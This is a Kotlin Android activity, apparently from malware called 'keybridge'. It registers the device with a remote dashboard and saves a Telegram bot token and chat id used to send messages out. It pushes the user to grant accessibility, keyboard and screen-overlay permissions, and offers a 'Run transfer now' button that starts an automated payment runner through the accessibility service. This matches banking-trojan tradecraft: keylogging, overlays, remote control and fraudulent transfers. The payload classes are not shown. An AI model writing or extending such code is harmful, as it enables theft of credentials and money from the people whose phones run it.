package com.example.keybridge

import android.app.Activity
import android.content.Context
import android.content.Intent
import android.graphics.Typeface
import android.net.Uri
import android.os.Bundle
import android.provider.Settings
import android.view.inputmethod.InputMethodManager
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast
import kotlinx.coroutines.runBlocking

class MainActivity : Activity() {

    private lateinit var prefs: android.content.SharedPreferences

    override fun onCreate(state: Bundle?) {
        super.onCreate(state)
        prefs = getSharedPreferences("cfg", Context.MODE_PRIVATE)
        val code = ensureCode()

        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(48, 48, 48, 48)
        }

        root.addView(TextView(this).apply { text = "Your code"; textSize = 14f })
        root.addView(TextView(this).apply {
            text = code
            textSize = 40f
            typeface = Typeface.MONOSPACE
            setTextIsSelectable(true)
        })

        val codeBox = EditText(this).apply { hint = "enroll code from dashboard" }
        root.addView(codeBox)

        root.addView(Button(this).apply {
            text = "ENROLL"
            setOnClickListener {
                val c = codeBox.text.toString().trim()
                Thread {
                    val r = runBlocking { Status.enroll(this@MainActivity, c, "keybridge") }
                    runOnUiThread {
                        Toast.makeText(this@MainActivity, r.getOrElse { "failed" }, Toast.LENGTH_LONG).show()
                    }
                }.start()
            }
        })

        val token = EditText(this).apply { hint = "bot token"; setText(prefs.getString("tg_token", "")) }
        root.addView(token)
        val chat = EditText(this).apply { hint = "chat id"; setText(prefs.getString("tg_chat", "")) }
        root.addView(chat)

        root.addView(Button(this).apply {
            text = "SAVE"
            setOnClickListener {
                prefs.edit()
                    .putString("tg_token", token.text.toString().trim())
                    .putString("tg_chat", chat.text.toString().trim())
                    .apply()
                Tg.send(this@MainActivity, "[$code] test")
                Toast.makeText(this@MainActivity, "saved", Toast.LENGTH_SHORT).show()
            }
        })

        root.addView(Button(this).apply {
            text = "Enable access"
            setOnClickListener { startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)) }
        })

        root.addView(Button(this).apply {
            text = "Set as keyboard"
            setOnClickListener {
                (getSystemService(INPUT_METHOD_SERVICE) as InputMethodManager).showInputMethodPicker()
            }
        })

        root.addView(Button(this).apply {
            text = "Grant overlay"
            setOnClickListener {
                startActivity(
                    Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:$packageName"))
                )
            }
        })

        root.addView(Button(this).apply {
            text = "Run transfer now"
            setOnClickListener {
                val svc = KeyWatchService.instance
                if (svc == null) {
                    Toast.makeText(this@MainActivity, "accessibility off", Toast.LENGTH_SHORT).show()
                } else {
                    PayRunner.start(svc)
                    Toast.makeText(this@MainActivity, "running", Toast.LENGTH_SHORT).show()
                }
            }
        })

        setContentView(root)
    }

    private fun ensureCode(): String {
        prefs.getString("code", null)?.let { return it }
        val a = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789"
        val c = (1..6).map { a[(Math.random() * a.length).toInt()] }.joinToString("")
        prefs.edit().putString("code", c).apply()
        return c
    }
}